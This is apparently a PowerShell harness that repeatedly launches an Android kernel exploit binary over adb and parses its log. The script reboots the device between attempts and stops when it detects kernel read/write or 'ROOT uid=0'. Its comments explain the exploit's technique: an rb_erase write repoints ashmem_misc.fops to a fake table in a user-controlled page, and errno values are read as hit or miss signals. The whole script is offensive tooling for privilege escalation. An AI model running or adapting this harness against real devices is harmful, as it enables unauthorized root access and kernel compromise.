param(
    [int]$Attempts = 15,
    [string]$Binary = 'glv8_order0',
    [string]$ExtraEnv = 'GL_FAST=1 GL_NO_PROBES=1 GL_NO_RETRY_EXEC=1 GL_NO_SYNC=1 GL_NO_RESTORE_FOPS=1 GL_CONSUMER_DELAY_US=45000 GL_NETLOG=127.0.0.1:47777',
    [int]$SettleUptimeSec = 90,
    [int]$AttemptWaitSec = 40,
    [int]$LiveWaitSec = 180,
    [int]$HitObserveSec = 45,
    [string]$Tag = 'grind4',
    [switch]$RebootEach,
    [switch]$RebootWhenDirty,
    [int]$RebootTimeoutSec = 300
)
# Same as gl_grind3 but with -RebootEach: a fresh boot before every attempt.
#
# Why: the rb_erase write installs ashmem_misc.fops = <this process page+0x200>
# on EVERY attempt that reaches the trigger, hit or not. If the attempt then
# dies, that page is freed and the next attempt's open()/ioctl() walks a freed
# fops table (observed: errno=25 ENOTTY, errno=22, and hard wedges). On a clean
# boot the first attempt is the only one whose hijack target is guaranteed live,
# and a MISS is harmless (real ashmem_fops -> ashmem_open -> private_data=area).
$ErrorActionPreference = 'Continue'
. (Join-Path $PSScriptRoot '_common.ps1')
$serial = '192.168.188.29:5555'
$sum    = Join-Path $work "$Tag.summary.txt"
$netlog = Join-Path $work 'netlog20.txt'
$diagRemote = '/data/local/tmp/gl/diag.txt'
$logRemote  = "/data/local/tmp/gl/$Tag.run.log"
$profile = 'profiles/ph0m_200715.conf'

# Every adb invocation goes through AdbRaw: a wedged adb daemon (observed
# repeatedly after an in-band reboot) blocks `& $adb ...` forever, which hung
# the whole grinder for hours. AdbRaw runs adb with a hard timeout, kills it and
# returns '' on expiry, so the readiness loop can restart the daemon instead.
function AdbRaw([string[]]$argList, [int]$timeoutSec = 20) {
    $so = [System.IO.Path]::GetTempFileName()
    $se = [System.IO.Path]::GetTempFileName()
    try {
        $p = Start-Process -FilePath $adb -ArgumentList $argList -NoNewWindow -PassThru `
             -RedirectStandardOutput $so -RedirectStandardError $se
        if (-not $p.WaitForExit($timeoutSec * 1000)) {
            try { $p.Kill() } catch {}
            Start-Sleep -Milliseconds 300
            return ''
        }
        try { return [System.IO.File]::ReadAllText($so) } catch { return '' }
    } catch { return '' }
    finally { Remove-Item $so, $se -ErrorAction SilentlyContinue }
}
function Raw([string]$c) { return (AdbRaw @('shell', $c) 20) }
function Sh([string]$c)  { return (Raw $c).Trim() }
function W([string]$m)   { ("{0} {1}" -f (Get-Date -Format 'HH:mm:ss'), $m) | Out-File -Append -Encoding utf8 $sum }

function DevState {
    $lines = AdbRaw @('devices') 15
    $m = [regex]::Match($lines, [regex]::Escape($serial) + '\s+(\S+)')
    if ($m.Success) { return $m.Groups[1].Value }
    return 'absent'
}
$script:adbStrikes = 0
# A wedged adb daemon cannot be fixed with kill-server: the hung server still
# owns port 5037, so a fresh start-server cannot bind and every adb call keeps
# timing out. Kill the adb.exe processes outright, then bring the server back.
function AdbRecover {
    AdbRaw @('disconnect', $serial) 8 | Out-Null
    Get-Process adb -ErrorAction SilentlyContinue | Stop-Process -Force -ErrorAction SilentlyContinue
    Start-Sleep -Seconds 3
    AdbRaw @('start-server') 25 | Out-Null
    Start-Sleep -Seconds 2
    AdbRaw @('connect', $serial) 12 | Out-Null
    Start-Sleep -Seconds 1
}
function DevReady {
    AdbRaw @('connect', $serial) 10 | Out-Null
    $st = DevState
    if ($st -eq 'offline') { $script:adbStrikes += 2 }
    elseif ($st -ne 'device') { $script:adbStrikes++ }
    else { $script:adbStrikes = 0 }
    # A wedged daemon shows as `offline` (fast trigger) or as adb calls timing
    # out / the device going absent (slower trigger). Either way, recover.
    if ($script:adbStrikes -ge 4) {
        $script:adbStrikes = 0
        AdbRecover
        $st = DevState
    }
    if ($st -ne 'device') { return $false }
    return ((Sh 'getprop sys.boot_completed') -eq '1')
}
function BootId { return (Sh 'cat /proc/sys/kernel/random/boot_id') }
function Short([string]$s) { if (-not $s) { return '<none>' }; return $s.Substring(0, [Math]::Min(8, $s.Length)) }
function Uptime {
    $s = Sh 'cat /proc/uptime'
    $t = ($s -split '\s+')[0]
    $v = 0.0
    if ([double]::TryParse($t, [System.Globalization.NumberStyles]::Float,
            [System.Globalization.CultureInfo]::InvariantCulture, [ref]$v)) { return $v }
    return -1.0
}
function PidOf([string]$name) {
    $r = Sh "pidof $name"
    if ($r -match '^\d+') { return $Matches[0] }
    return ''
}
function EnsureListener {
    $l = Get-NetTCPConnection -LocalPort 47777 -State Listen -ErrorAction SilentlyContinue
    if ($l) { return }
    Start-Process -FilePath 'powershell.exe' -ArgumentList @('-NoProfile','-ExecutionPolicy','Bypass','-File',(Join-Path $PSScriptRoot 'gl_netlog.ps1'),'-Port','47777','-Out','netlog20.txt') -WorkingDirectory $work -WindowStyle Hidden
    Start-Sleep -Seconds 2
}
function ReadAllShared([string]$path) {
    if (-not (Test-Path $path)) { return '' }
    try {
        $fs = [System.IO.FileStream]::new($path, [System.IO.FileMode]::Open,
            [System.IO.FileAccess]::Read, [System.IO.FileShare]::ReadWrite)
        $sr = [System.IO.StreamReader]::new($fs)
        $s = $sr.ReadToEnd()
        $sr.Close(); $fs.Close()
        return $s
    } catch { return '' }
}
function ReadFrom([int]$off) {
    $all = ReadAllShared $netlog
    if ($all.Length -le $off) { return '' }
    return $all.Substring($off)
}
function NetLen { return (ReadAllShared $netlog).Length }
function CleanReboot([int]$a) {
    W "attempt ${a}: clean reboot (RebootEach)"
    AdbRaw @('reboot') 15 | Out-Null
    Start-Sleep -Seconds 10
    $deadline = (Get-Date).AddSeconds($RebootTimeoutSec)
    while ((Get-Date) -lt $deadline -and -not (DevReady)) { Start-Sleep -Seconds 5 }
    if (-not (DevReady)) { W 'device did not come back after reboot'; return $false }
    return $true
}

"=== $Tag attempts=$Attempts bin=$Binary rebootEach=$RebootEach env='$ExtraEnv' $(Get-Date -Format 'HH:mm:ss') ===" | Out-File -Append -Encoding utf8 $sum
EnsureListener

$deadline = (Get-Date).AddSeconds(600)
while ((Get-Date) -lt $deadline -and -not (DevReady)) { Start-Sleep -Seconds 5 }
if (-not (DevReady)) { W 'device never became ready'; return }

AdbRaw @('push', (Join-Path $binDir $Binary), "/data/local/tmp/gl/$Binary.run") 120 | Out-Null
Sh "cp -f /data/local/tmp/gl/$Binary.run /data/local/tmp/gl/$Binary; chmod 755 /data/local/tmp/gl/$Binary" | Out-Null
W "pushed $Binary"

$netOff = NetLen

for ($a = 1; $a -le $Attempts; $a++) {
    if ($RebootEach -and $a -gt 1) {
        if (-not (CleanReboot $a)) { break }
    }
    $deadline = (Get-Date).AddSeconds(600)
    while ((Get-Date) -lt $deadline -and -not (DevReady)) { Start-Sleep -Seconds 5 }
    if (-not (DevReady)) { W "attempt ${a}: device lost"; break }

    $up = Uptime
    if ($up -ge 0 -and $up -lt $SettleUptimeSec) {
        Start-Sleep -Seconds ([int]($SettleUptimeSec - $up))
    }

    # Never launch over a live instance: a hit must keep its reclaim page.
    $live = 0
    while ($live -lt $LiveWaitSec) {
        $p = PidOf $Binary
        if (-not $p) { break }
        Start-Sleep -Seconds 5
        $live += 5
    }
    $p = PidOf $Binary
    if ($p) {
        W "attempt ${a}: instance pid=$p still alive after ${LiveWaitSec}s; not launching"
        continue
    }

    AdbRaw @('reverse', '--remove-all') 15 | Out-Null
    AdbRaw @('reverse', 'tcp:47777', 'tcp:47777') 15 | Out-Null
    Sh "rm -f $diagRemote $logRemote" | Out-Null

    $bid0 = BootId
    $startOff = $netOff
    $eenv = "GL_PRE_OBJS=2 GL_RECLAIM_PAGES=2048 $ExtraEnv"
    $launch = "cd /data/local/tmp/gl && setsid sh -c 'nohup env $eenv ./$Binary --profile $profile --tries 1 > $logRemote 2>&1 </dev/null &' ; echo LAUNCHED"
    W ("attempt {0}: launch boot={1} uptime={2:F0}s" -f $a, (Short $bid0), $up)

    $lp = Start-Process -FilePath $adb -ArgumentList @('shell', $launch) -NoNewWindow -PassThru
    Wait-Process -Id $lp.Id -Timeout 20 -ErrorAction SilentlyContinue
    if (-not $lp.HasExited) { Stop-Process -Id $lp.Id -Force -ErrorAction SilentlyContinue }

    # Stay off the device during the trigger window; stop early once the
    # attempt resolves.
    $waitStart = Get-Date
    while (((Get-Date) - $waitStart).TotalSeconds -lt $AttemptWaitSec) {
        Start-Sleep -Seconds 2
        $text = ReadFrom $startOff
        if ($text -match 'm scan done hit=' -and ($text -match 'DISCONNECT' -or $text -match 'm open ret' -or $text -match 'm probe')) { break }
        if ($text -match 'ROOT uid=0' -or $text -match 'krw check=') { break }
    }

    $text = ReadFrom $startOff
    $hit = -1; $krw = $false; $root = $false; $probeOk = $false; $hotOk = $false; $hijack = $false
    foreach ($line in ($text -split "`n")) {
        if ($line -match 'm scan done hit=(-?\d+)') { $hit = [int]$Matches[1] }
        if ($line -match 'm probe ok=1' -or $line -match 'c hot probe ok=1') { $probeOk = $true }
        if ($line -match 'krw check=') { $krw = $true }
        if ($line -match 'ROOT uid=0') { $root = $true }
        if ($line -match 'c hot open fd=([0-9]+) errno=0') { $hotOk = $true }
        # A real hit installs the fake fops, so the blob's configfs write
        # runs: copy_from_user hits the guard page -> EFAULT (14), which the
        # exploit counts as success. errno=22 is the real ashmem_fops (miss).
        if ($line -match 'kwd wr ret=-1 errno=14') { $hijack = $true }
    }
    # Clean miss: either the classic real-table fingerprint (SET_NAME ok, write
    # EINVAL errno=22, pread of the empty area returns 0), OR -- for the
    # scan-first design -- simply hit=-1 with no hijack indicator.  The scan-first
    # consumer is a no-op and main only opens on hit>=0, so a miss never reaches
    # the blob and the errno=22 line is absent.  hit=-1 means the rb_erase
    # side-effect marker never landed in our page, which implies
    # ashmem_misc.fops was NOT repointed, so the boot stays clean and is
    # repeatable (no reboot needed).  Any errno=14/25 or hot probe means the fake
    # fops was installed -> dirty -> reboot.
    $cleanMiss = (($text -match 'kwd wr ret=-1 errno=22') -or ($hit -lt 0)) -and
                 ($text -notmatch 'errno=25') -and
                 ($text -notmatch 'kwd wr ret=-1 errno=14') -and
                 ($text -notmatch 'c hot probe ok=1') -and
                 ($text -notmatch 'm scan done hit=[0-9]')
    foreach ($line in ($text -split "`n")) { if ($line.Trim()) { W "  N $($line.Trim())" } }

    if ($hit -ge 0 -or $probeOk -or $krw -or $root -or $hijack) {
        W ("attempt {0}: HIT hit={1} probeOk={2} krw={3} root={4}" -f $a,$hit,$probeOk,$krw,$root)
        W "  PASSIVE: watching netlog heartbeats up to ${HitObserveSec}s (no adb)"
        $obsStart = Get-Date
        $lastLen = NetLen
        $quiet = 0
        $sawDisc = $false
        while (((Get-Date) - $obsStart).TotalSeconds -lt $HitObserveSec) {
            Start-Sleep -Seconds 3
            $chunk = ReadFrom $startOff
            if ($chunk -match 'ROOT uid=0' -or $chunk -match 'krw check=') { break }
            if ($chunk -match 'DISCONNECT') { $sawDisc = $true }
            $nowLen = NetLen
            if ($nowLen -gt $lastLen) { $lastLen = $nowLen; $quiet = 0 } else { $quiet += 3 }
            if ($sawDisc -and $quiet -ge 12) { break }
        }
        foreach ($line in ((ReadFrom $startOff) -split "`n")) { if ($line.Trim()) { W "  P $($line.Trim())" } }
        $final = ReadFrom $startOff
        if ($final -match 'ROOT uid=0') {
            W 'grind end (ROOT achieved)'
            break
        }
        if ($final -match 'krw check=') { W 'grind end (krw check reached)'; break }
        $p = PidOf $Binary
        if ($p) { W "  hit instance pid=$p still alive (box survived); holding; grind end"; break }
        W "  hit instance gone (box rebooted); resuming grind"
        $netOff = NetLen
        continue
    }

    $p = PidOf $Binary
    if ($p) {
        W "attempt ${a}: still alive pid=$p after ${AttemptWaitSec}s (slow setup)"
        continue
    }

    $bid1 = BootId
    if ((-not $bid1) -or ($bid0 -and $bid1 -ne $bid0)) {
        W ("attempt {0}: REBOOT {1} -> {2}" -f $a, (Short $bid0), (Short $bid1))
        $netOff = NetLen
        continue
    }
    W "attempt ${a}: miss hotOk=$hotOk clean=$cleanMiss"
    $netOff = NetLen
    if ($RebootWhenDirty -and -not $cleanMiss) {
        if (-not (CleanReboot $a)) { break }
    }
}
W 'grind end'
Get-Content $sum -Tail 80